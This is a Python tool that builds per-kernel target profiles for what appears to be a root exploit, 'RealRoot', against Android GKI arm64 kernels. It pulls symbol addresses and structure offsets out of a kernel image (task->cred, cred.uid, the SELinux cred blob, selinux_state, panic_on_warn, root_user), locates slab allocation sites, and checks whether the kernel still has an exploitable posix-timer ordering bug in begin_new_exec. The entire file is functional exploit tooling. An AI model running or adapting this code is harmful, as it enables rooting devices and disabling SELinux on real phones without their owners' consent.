#!/usr/bin/env python3
"""Derive a RealRoot target_profile from a GKI arm64 kernel Image.

Pipeline:
  1. Recover kallsyms with vmlinux-to-elf and map symbol virtual addresses.
  2. Parse embedded BTF for task_struct.cred, cred.uid, sizeof(task_struct),
     sizeof(cred), sizeof(k_itimer), k_itimer.it, cred_security_struct and
     the kmem_cache_alloc trace event fields.
  3. Disassemble and cross-check:
     - do_timer_create: `bl kmem_cache_alloc` followed by `cbz x0`
     - init_posix_timers / posixtimer_init: timer cache size
     - copy_process / dup_task_struct: task allocation call site
     - prepare_creds: task->cred offset and cred copy size
     - cred_init: cred cache size
     - begin_new_exec: timer cleanup ordering (pre-fix vs fixed)
  4. Parse built-in LSM metadata and CONFIG_LSM order to compute the SELinux
     cred blob offset.
  5. Print a target_profile initializer and profile-dependent constants.

Usage:
  derive_profile.py <Image> <cache.pkl> <profile_name> <kernel_release>
      [--slab-order N] [--slab-size BYTES] [--device-match PREFIX]
"""
import argparse
import os
import pickle
import re
import struct
import sys
import zlib
import capstone

# ---------------------------------------------------------------------------
# kallsyms
# ---------------------------------------------------------------------------

def load_syms(image_path, cache):
    if os.path.exists(cache):
        with open(cache, 'rb') as f:
            return pickle.load(f)
    candidates = [
        os.environ.get('VMLINUX_TO_ELF'),
        os.path.join(os.path.dirname(__file__), 'vmlinux-to-elf'),
    ]
    for path in candidates:
        if path and os.path.isdir(path):
            sys.path.insert(0, path)
            break
    try:
        from vmlinux_to_elf.core.auto_unpack import VmlinuzDecompressor
        from vmlinux_to_elf.core.kallsyms import KallsymsFinder
    except ImportError as exc:
        raise SystemExit(
            "vmlinux-to-elf is not importable. Install it or set "
            "VMLINUX_TO_ELF to its checkout directory."
        ) from exc
    with open(image_path, 'rb') as f:
        data = f.read()
    dec = VmlinuzDecompressor(data).decompressed
    with open(image_path + '.bin', 'wb') as f:
        f.write(dec)
    k = KallsymsFinder(dec, 64, False, None)
    syms = {}
    for a, n in zip(k.kernel_addresses, k.symbol_names):
        syms[n[1:]] = a
    with open(cache, 'wb') as f:
        pickle.dump(syms, f)
    with open(cache.replace('.pkl', '.kallsyms'), 'w') as f:
        for name, a in syms.items():
            f.write(f'{a:016x} {name}\n')
    return syms

# ---------------------------------------------------------------------------
# BTF
# ---------------------------------------------------------------------------

KIND_INT = 1
KIND_PTR = 2
KIND_ARRAY = 3
KIND_STRUCT = 4
KIND_UNION = 5
KIND_ENUM = 6
KIND_FWD = 7
KIND_TYPEDEF = 8
KIND_VOLATILE = 9
KIND_CONST = 10
KIND_RESTRICT = 11
KIND_FUNC = 12
KIND_FUNC_PROTO = 13
KIND_VAR = 14
KIND_DATASEC = 15
KIND_FLOAT = 16
KIND_DECL_TAG = 17
KIND_TYPE_TAG = 18
KIND_ENUM64 = 19

BTF_FIXED = {
    KIND_INT: 4, KIND_PTR: 0, KIND_ARRAY: 12, KIND_ENUM: 8, KIND_FWD: 0,
    KIND_TYPEDEF: 0, KIND_VOLATILE: 0, KIND_CONST: 0, KIND_RESTRICT: 0,
    KIND_FUNC: 0, KIND_FUNC_PROTO: 8, KIND_VAR: 4, KIND_DATASEC: 12,
    KIND_FLOAT: 0, KIND_DECL_TAG: 4, KIND_TYPE_TAG: 0, KIND_ENUM64: 12,
}

def find_btf(data):
    sig = b'\x9f\xeb\x01\x00\x18\x00\x00\x00'
    best = None
    cur = 0
    while True:
        pos = data.find(sig, cur)
        if pos < 0:
            break
        cur = pos + 1
        if pos + 24 > len(data):
            continue
        magic, version, flags, hdr_len, type_off, type_len, str_off, str_len = \
            struct.unpack_from('<HBBIIIII', data, pos)
        if magic != 0xeb9f or version != 1 or hdr_len < 24:
            continue
        total = hdr_len + max(type_off + type_len, str_off + str_len)
        if total <= hdr_len or pos + total > len(data):
            continue
        strings = pos + hdr_len + str_off
        if str_len != 0 and data[strings] == 0 and \
                str_off + str_len >= type_off + type_len:
            str_end = strings + str_len
            scan = str_end
            while scan < len(data) and scan - str_end < (1 << 20):
                b = data[scan]
                if b == 0:
                    if scan + 1 < len(data) and 0x20 <= data[scan + 1] < 0x7f:
                        scan += 1
                        continue
                    break
                if 0x20 <= b < 0x7f:
                    nxt = data.find(b'\0', scan, min(scan + 256, len(data)))
                    if nxt >= 0:
                        scan = nxt
                        continue
                    break
                break
            if scan > str_end:
                total = max(total, scan - pos)
        blob = data[pos:pos + total]
        if best is None or len(blob) > len(best):
            best = blob
    return best

class Btf:
    def __init__(self, raw):
        magic, version, flags, hdr_len, type_off, type_len, str_off, str_len = \
            struct.unpack_from('<HBBIIIII', raw, 0)
        self.strings = raw[hdr_len + str_off:]
        types_raw = raw[hdr_len + type_off:hdr_len + type_off + type_len]
        self.types = {}
        self.by_name = {}
        cur = 0
        tid = 1
        while cur < len(types_raw):
            name_off, info, size_or_type = struct.unpack_from('<III', types_raw, cur)
            cur += 12
            kind = (info >> 24) & 0x1f
            vlen = info & 0xffff
            name = self.string(name_off)
            item = {'id': tid, 'name': name, 'kind': kind,
                    'size': size_or_type, 'members': []}
            if kind in (KIND_STRUCT, KIND_UNION):
                for _ in range(vlen):
                    no, mt, bo = struct.unpack_from('<III', types_raw, cur)
                    cur += 12
                    item['members'].append((self.string(no), mt, bo & 0xffffff))
            elif kind == KIND_ENUM:
                cur += vlen * 8
            elif kind == KIND_ENUM64:
                cur += vlen * 12
            else:
                unit = BTF_FIXED.get(kind)
                if unit is None:
                    raise ValueError(f'unsupported BTF kind {kind}')
                if kind in (KIND_FUNC_PROTO, KIND_DATASEC):
                    cur += unit * vlen
                else:
                    cur += unit
            self.types[tid] = item
            self.by_name.setdefault(name, []).append(tid)
            tid += 1

    def string(self, off):
        if off == 0:
            return ''
        end = self.strings.find(b'\0', off)
        if end < 0:
            end = len(self.strings)
        return self.strings[off:end].decode('latin1')

    def named_struct(self, name):
        cands = [self.types[i] for i in self.by_name.get(name, [])
                 if self.types[i]['kind'] in (KIND_STRUCT, KIND_UNION)]
        if not cands:
            return None
        return max(cands, key=lambda x: len(x['members']))

    def resolve(self, tid):
        seen = set()
        while tid and tid not in seen:
            seen.add(tid)
            it = self.types.get(tid)
            if not it:
                return None
            if it['kind'] not in (KIND_TYPEDEF, KIND_VOLATILE, KIND_CONST,
                                  KIND_RESTRICT, KIND_TYPE_TAG):
                return it
            tid = it['size']
        return None

    def find_member(self, item, name, base=0, depth=0, seen=None):
        if seen is None:
            seen = set()
        if depth > 64 or item['id'] in seen:
            return None
        seen.add(item['id'])
        for mname, mt, bo in item['members']:
            off = base + bo
            if mname == name:
                return off // 8
            if mname == '':
                ch = self.resolve(mt)
                if ch and ch['kind'] in (KIND_STRUCT, KIND_UNION):
                    r = self.find_member(ch, name, off, depth + 1, seen)
                    if r is not None:
                        return r
        return None

    def field(self, struct_name, field_name):
        it = self.named_struct(struct_name)
        return self.find_member(it, field_name) if it else None

    def size(self, struct_name):
        it = self.named_struct(struct_name)
        return it['size'] if it else None

# ---------------------------------------------------------------------------
# disassembly helpers
# ---------------------------------------------------------------------------

class Dis:
    def __init__(self, img, base, syms):
        self.img, self.base = img, base
        self.md = capstone.Cs(capstone.CS_ARCH_ARM64, capstone.CS_MODE_LITTLE_ENDIAN)
        self.sorted = sorted(set(syms.values()))

    def extent(self, va, cap=0x2000):
        nxt = None
        for a in self.sorted:
            if a > va:
                nxt = a
                break
        if nxt is None:
            return cap
        return min(nxt - va, cap)

    def fn(self, syms, name, rng=None):
        va = syms[name]
        if rng is None:
            rng = self.extent(va)
        return va, list(self.md.disasm(self.img[va - self.base:va - self.base + rng], va))

    @staticmethod
    def bl_target(ins):
        if ins.mnemonic != 'bl':
            return None
        try:
            return int(ins.op_str.lstrip('#'), 16)
        except ValueError:
            return None

# ---------------------------------------------------------------------------
# LSM metadata
# ---------------------------------------------------------------------------

KNOWN_LSMS = {
    'capability', 'landlock', 'lockdown', 'yama', 'loadpin', 'safesetid',
    'integrity', 'selinux', 'smack', 'tomoyo', 'apparmor', 'ipe', 'bpf',
}

def find_lsm_order(data):
    best = None
    for m in re.finditer(rb'[ -~]{8,256}', data):
        s = m.group()
        if b'selinux' not in s or b',' not in s:
            continue
        try:
            t = s.decode('ascii')
        except UnicodeDecodeError:
            continue
        parts = t.split(',')
        if len(parts) >= 3 and all(p in KNOWN_LSMS for p in parts):
            if best is None or len(parts) > len(best.split(',')):
                best = t
    return best

def derive_lsm_cred_offset(data, syms):
    base = syms['_text']

    def rd(va, n):
        off = va - base
        if off < 0 or off + n > len(data):
            return None
        return data[off:off + n]

    def cstr(va):
        b = rd(va, 128)
        if not b:
            return '?'
        return b.split(b'\0')[0].decode('latin1')

    start = syms['__start_lsm_info']
    end = syms['__end_lsm_info']
    entries = []
    for va in range(start, end, 48):
        b = rd(va, 48)
        if not b:
            break
        namep, order, _pad, flags, _enabled, _init, blobs = \
            struct.unpack('<QiIQQQQ', b)
        lbs_cred = 0
        if blobs:
            bb = rd(blobs, 4)
            if bb:
                lbs_cred = struct.unpack('<i', bb)[0]
        entries.append({'name': cstr(namep), 'order': order,
                        'flags': flags, 'blobs': blobs, 'lbs_cred': lbs_cred})

    order_str = find_lsm_order(data)
    if not order_str:
        raise RuntimeError('no CONFIG_LSM order string found in image')
    order_names = order_str.split(',')

    ordered = []
    for e in entries:
        if e['order'] == -1:
            ordered.append(e)
    for nm in order_names:
        for e in entries:
            if e['order'] == 0 and e['name'] == nm and e not in ordered:
                ordered.append(e)
    for e in entries:
        if e['order'] == 1 and e not in ordered:
            ordered.append(e)
    for e in entries:
        if e not in ordered:
            ordered.append(e)

    off = 0
    sel_off = None
    for e in ordered:
        if e['lbs_cred'] > 0:
            # lsm_set_blob_sizes() aligns each LSM blob to 8 bytes and
            # rewrites lbs_cred from its size to its offset.
            off = (off + 7) & ~7
            if e['name'] == 'selinux':
                sel_off = off
            off += e['lbs_cred']
    if sel_off is None:
        raise RuntimeError('selinux has no cred blob in LSM metadata')
    return sel_off, off, order_str, ordered

# ---------------------------------------------------------------------------
# vulnerability ordering
# ---------------------------------------------------------------------------

TIMER_CLEANUP_CALLS = ('posix_cpu_timers_exit', 'exit_itimers', 'flush_itimer_signals')
FALLIBLE_CALLS = ('exec_mmap', 'set_mm_exe_file', 'exec_task_namespaces')

def check_exec_order(insns, syms):
    tracked = {}
    for name in TIMER_CLEANUP_CALLS + FALLIBLE_CALLS + ('de_thread', 'unshare_files'):
        if name in syms:
            tracked[syms[name]] = name
    calls = []
    for ins in insns:
        tgt = Dis.bl_target(ins)
        if tgt in tracked:
            calls.append((tracked[tgt], ins.address))
    cleanup = next((i for i, (n, _) in enumerate(calls)
                    if n in TIMER_CLEANUP_CALLS), None)
    fallible = next((i for i, (n, _) in enumerate(calls)
                     if n in FALLIBLE_CALLS), None)
    de_thread = next((i for i, (n, _) in enumerate(calls)
                      if n == 'de_thread'), None)
    if cleanup is None or fallible is None:
        raise RuntimeError(f'begin_new_exec call order incomplete: {calls}')
    vulnerable = cleanup > fallible
    if de_thread is not None and cleanup < de_thread:
        vulnerable = False
    return vulnerable, calls

# ---------------------------------------------------------------------------
# KMI / sizes
# ---------------------------------------------------------------------------

def derive_kmi(release):
    m = re.search(r'-android(\d+)-', release)
    v = re.match(r'(\d+\.\d+)', release)
    if m and v:
        return f'android{m.group(1)}-{v.group(1)}'
    if v:
        return {'6.1': 'android14-6.1', '6.6': 'android15-6.6',
                '6.12': 'android16-6.12'}.get(v.group(1), '')
    return ''

def align_up(value, align):
    return ((value + align - 1) // align) * align

def task_cache_max(release, task_bytes, img):
    pos = img.find(b'IKCFG_ST')
    if pos >= 0:
        end = img.find(b'IKCFG_ED', pos + 8)
        if end > pos:
            try:
                cfg = zlib.decompress(img[pos + 8:end], 31).decode('ascii', 'ignore')
                m = re.search(r'^CONFIG_GKI_TASK_STRUCT_VENDOR_SIZE_MAX=(\d+)\s*$',
                              cfg, re.M)
                if m:
                    return task_bytes + int(m.group(1))
            except Exception:
                pass
    m = re.match(r'(\d+)\.(\d+)', release)
    if m:
        major, minor = int(m.group(1)), int(m.group(2))
        if (major, minor) in ((6, 1), (6, 6)):
            return 0x16c0
        if (major, minor) == (6, 12):
            return 0x1640
    return task_bytes

# ---------------------------------------------------------------------------
# main
# ---------------------------------------------------------------------------

def main():
    parser = argparse.ArgumentParser(
        description="Derive a RealRoot target_profile from a GKI arm64 kernel Image."
    )
    parser.add_argument("image", help="uncompressed kernel Image")
    parser.add_argument("cache", help="kallsyms cache path (e.g. Image.cache.pkl)")
    parser.add_argument("name", help="profile name (e.g. gt6-1701)")
    parser.add_argument("release", help="exact uname -r string for this kernel")
    parser.add_argument("--slab-order", type=int, default=1,
                        help="SLUB order for the timer/task caches (default: 1)")
    parser.add_argument("--slab-size", type=int, default=8192,
                        help="SLUB size for the timer/task caches (default: 8192)")
    parser.add_argument("--device-match", default=None,
                        help="optional ro.product.device/model prefix pin")
    args = parser.parse_args()
    image, cache = args.image, args.cache
    name, release = args.name, args.release
    syms = load_syms(image, cache)
    binpath = image + '.bin'
    with open(binpath if os.path.exists(binpath) else image, 'rb') as f:
        img = f.read()
    base = syms['_text']
    d = Dis(img, base, syms)

    # --- BTF layout
    btf_blob = find_btf(img)
    if not btf_blob:
        raise RuntimeError('kernel carries no embedded BTF')
    btf = Btf(btf_blob)
    task_cred = btf.field('task_struct', 'cred')
    cred_uid = btf.field('cred', 'uid')
    sizeof_task = btf.size('task_struct')
    sizeof_cred = btf.size('cred')
    sizeof_kitimer = btf.size('k_itimer')
    kitimer_it = btf.field('k_itimer', 'it')
    if None in (task_cred, cred_uid, sizeof_task, sizeof_cred, sizeof_kitimer,
                kitimer_it):
        raise RuntimeError('BTF missing task_struct/cred/k_itimer layout')
    # Newer kernels expose cred_security_struct in BTF; the exploit writes
    # SELinux's osid and sid at blob offsets +0 and +4.
    cred_sec = btf.named_struct('cred_security_struct')
    cred_sec_note = ''
    if cred_sec is not None:
        cred_sec_osid = btf.find_member(cred_sec, 'osid')
        cred_sec_sid = btf.find_member(cred_sec, 'sid')
        if cred_sec_osid != 0 or cred_sec_sid != 4:
            raise RuntimeError(
                f'cred_security_struct layout moved: osid={cred_sec_osid} '
                f'sid={cred_sec_sid}')
        cred_sec_note = f' cred_security={cred_sec["size"]:#x} osid=+0 sid=+4'
    # Trace record layout relative to the kmem_cache_alloc call_site field.
    # 6.18 added __data_loc_name to the event, moving bytes_req/bytes_alloc.
    ev_call = btf.field('trace_event_raw_kmem_cache_alloc', 'call_site')
    ev_req = btf.field('trace_event_raw_kmem_cache_alloc', 'bytes_req')
    ev_alloc = btf.field('trace_event_raw_kmem_cache_alloc', 'bytes_alloc')
    if None in (ev_call, ev_req, ev_alloc):
        trace_req_off, trace_alloc_off = 16, 24
    else:
        trace_req_off = ev_req - ev_call
        trace_alloc_off = ev_alloc - ev_call

    # --- timer site: first bl kmem_cache_alloc in do_timer_create, next insn
    va, insns = d.fn(syms, 'do_timer_create')
    timer_site = None
    timer_alloc_fns = {syms[n] for n in ('kmem_cache_alloc', 'kmem_cache_alloc_noprof')
                       if n in syms}
    for i, ins in enumerate(insns):
        if d.bl_target(ins) in timer_alloc_fns:
            timer_site = insns[i + 1].address
            break
    assert timer_site, 'timer alloc bl not found'

    # --- TIMER_ALLOC from init_posix_timers/posixtimer_init, cross-check BTF
    init_fn = 'init_posix_timers' if 'init_posix_timers' in syms else 'posixtimer_init'
    _, insns = d.fn(syms, init_fn)
    timer_alloc = None
    cache_create_fns = {syms[n] for n in ('kmem_cache_create', '__kmem_cache_create_args')
                        if n in syms}
    for ins in insns:
        if ins.mnemonic == 'mov' and ins.op_str.startswith('w1, #'):
            timer_alloc = int(ins.op_str.split('#')[1], 0)
        if d.bl_target(ins) in cache_create_fns and timer_alloc:
            break
    assert timer_alloc == sizeof_kitimer, \
        f'timer alloc {timer_alloc:#x} != BTF k_itimer {sizeof_kitimer:#x}'

    # --- task alloc site (copy_process in older kernels, dup_task_struct in 6.18)
    cp_va, insns = d.fn(syms, 'copy_process')
    task_site = None
    task_site_fn = 'copy_process'
    task_alloc_fns = {syms[n] for n in ('kmem_cache_alloc_node',
                                        'kmem_cache_alloc_node_noprof')
                      if n in syms}
    for i, ins in enumerate(insns):
        if d.bl_target(ins) in task_alloc_fns:
            task_site = insns[i + 1].address
            break
    if task_site is None and 'dup_task_struct' in syms:
        _, dins = d.fn(syms, 'dup_task_struct')
        for i, ins in enumerate(dins):
            if d.bl_target(ins) in task_alloc_fns:
                task_site = dins[i + 1].address
                task_site_fn = 'dup_task_struct'
                break
    assert task_site, 'task alloc bl not found'

    # --- prepare_creds: verify BTF task->cred and cred size in code
    _, insns = d.fn(syms, 'prepare_creds')
    sp_reg = None
    saw_cred_ldr = False
    cred_req = None
    for ins in insns:
        if ins.mnemonic == 'mrs' and 'sp_el0' in ins.op_str:
            sp_reg = ins.op_str.split(',')[0].strip()
        if sp_reg and ins.mnemonic == 'ldr' and f'[{sp_reg},' in ins.op_str:
            try:
                off = int(ins.op_str.split('#')[1].rstrip(']'), 16)
            except (IndexError, ValueError):
                off = None
            if off == task_cred:
                saw_cred_ldr = True
        if cred_req is None and ins.mnemonic == 'mov' and ins.op_str.startswith('w2, #'):
            cred_req = int(ins.op_str.split('#')[1], 0)
        if d.bl_target(ins) in (syms.get('memmove'), syms.get('__memcpy')) and cred_req:
            break
    assert saw_cred_ldr, f'prepare_creds does not load task->cred at {task_cred:#x}'
    assert cred_req == sizeof_cred, \
        f'cred memcpy size {cred_req:#x} != BTF cred {sizeof_cred:#x}'

    # --- cred_init cache size cross-check
    _, insns = d.fn(syms, 'cred_init')
    cred_init_size = None
    for ins in insns:
        if ins.mnemonic == 'mov' and ins.op_str.startswith('w1, #'):
            cred_init_size = int(ins.op_str.split('#')[1], 0)
        if d.bl_target(ins) in cache_create_fns and cred_init_size:
            break
    assert cred_init_size == sizeof_cred, \
        f'cred_init size {cred_init_size:#x} != BTF cred {sizeof_cred:#x}'

    # --- begin_new_exec vulnerability ordering
    bne_va, insns = d.fn(syms, 'begin_new_exec')
    vulnerable, calls = check_exec_order(insns, syms)
    posix_off = next((addr - bne_va for n, addr in calls
                      if n == 'posix_cpu_timers_exit'), None)

    # --- LSM cred blob offset
    selinux_cred_off, cred_blob_total, lsm_order, lsm_entries = \
        derive_lsm_cred_offset(img, syms)

    # --- derived sizes
    cred_alloc = align_up(sizeof_cred, 64)
    task_max = task_cache_max(release, sizeof_task, img)
    kmi = derive_kmi(release)

    def S(n):
        return syms[n]

    print(f'// derived by tools/derive_profile.py from {os.path.basename(image)}')
    print(f'// _text={base:#x} do_timer_create+{timer_site - S("do_timer_create"):#x} '
          f'posix_cpu_timers_exit@begin_new_exec+{posix_off:#x} '
          f'({"PRE-FIX/vulnerable" if vulnerable else "FIXED - do not use"})')
    print(f'// BTF: task_struct={sizeof_task:#x} cred={sizeof_cred:#x} '
          f'k_itimer={sizeof_kitimer:#x} task->cred={task_cred:#x} '
          f'cred.uid={cred_uid:#x} k_itimer.it={kitimer_it:#x}'
          f'{cred_sec_note}')
    print(f'// trace kmem_cache_alloc: call_site={ev_call:#x} '
          f'bytes_req=+{trace_req_off} bytes_alloc=+{trace_alloc_off}')
    print(f'// LSM: selinux_cred_off={selinux_cred_off:#x} '
          f'cred_blob_total={cred_blob_total:#x} order={lsm_order}')
    print(f'// begin_new_exec calls: ' +
          ', '.join(f'{n}+{a - bne_va:#x}' for n, a in calls))
    print(f'// task_alloc_site={task_site_fn}+{task_site - syms[task_site_fn]:#x}')
    print(f'static const struct target_profile profile_{name.replace("-", "_")} = {{')
    print(f'    "{name}",')
    print(f'    "{release}",')
    print(f'    4096UL, 12, {args.slab_order}, {args.slab_size}UL,')
    print(f'    {timer_site:#x}ULL,  /* static_timer_site */')
    print(f'    {timer_site & 0x1fffff:#x}ULL,  /* timer_site_low21 */')
    print(f'    {S("selinux_state"):#x}ULL,  /* selinux_state_static */')
    print(f'    {S("panic_on_warn"):#x}ULL,  /* panic_on_warn_static */')
    print(f'    {cp_va & 0x1fffff:#x}ULL,  /* copy_process_low21 */')
    print(f'    {S("root_user"):#x}ULL,  /* root_user_static */')
    print(f'    {S("init_user_ns"):#x}ULL,  /* init_user_ns_static */')
    print(f'    {S("init_ucounts"):#x}ULL,  /* init_ucounts_static */')
    print(f'    {S("init_groups"):#x}ULL,  /* init_groups_static */')
    print(f'    0xffffff0000000000ULL,  /* linear_min */')
    print(f'    0xffffffffffffffffULL,  /* linear_max */')
    print(f'    {task_site & 0x1fffff:#x}ULL,  /* task_alloc_site_low21 ({task_site_fn}) */')
    print(f'    {sizeof_task:#x}ULL,  /* task_alloc_bytes (fallback only) */')
    print(f'    "{kmi}",  /* kmi */')
    print(f'    {timer_alloc:#x}ULL,  /* timer_alloc */')
    print(f'    {sizeof_cred:#x}ULL,  /* cred_req */')
    print(f'    {cred_alloc:#x}ULL,  /* cred_alloc */')
    print(f'    {cred_uid}U,  /* cred_uid_off */')
    print(f'    {task_cred:#x}ULL,  /* off_task_cred */')
    print(f'    {selinux_cred_off}U,  /* selinux_cred_off */')
    print(f'    {task_max:#x}ULL,  /* task_alloc_max */')
    dm = f'"{args.device_match}"' if args.device_match else 'NULL'
    print(f'    {dm},  /* device_match */')
    print(f'    {kitimer_it:#x}U,  /* k_itimer_it_off */')
    print(f'    {trace_req_off}U,  /* trace_req_off */')
    print(f'    {trace_alloc_off}U,  /* trace_alloc_off */')
    print('};')
    print()
    print('// profile-dependent build constants:')
    print(f'#define TIMER_ALLOC {timer_alloc:#x}ULL')
    print(f'#define CRED_REQ {sizeof_cred:#x}ULL')
    print(f'#define CRED_ALLOC {cred_alloc:#x}ULL')
    print(f'#define CRED_UID_OFF {cred_uid:#x}ULL')
    print(f'#define OFF_TASK_CRED {task_cred:#x}ULL')
    print(f'#define SELINUX_CRED_OFF {selinux_cred_off:#x}ULL')
    print(f'#define TASK_ALLOC_MAX {task_max:#x}ULL')

if __name__ == '__main__':
    try:
        main()
    except (AssertionError, RuntimeError) as exc:
        raise SystemExit(f'error: {exc}') from exc
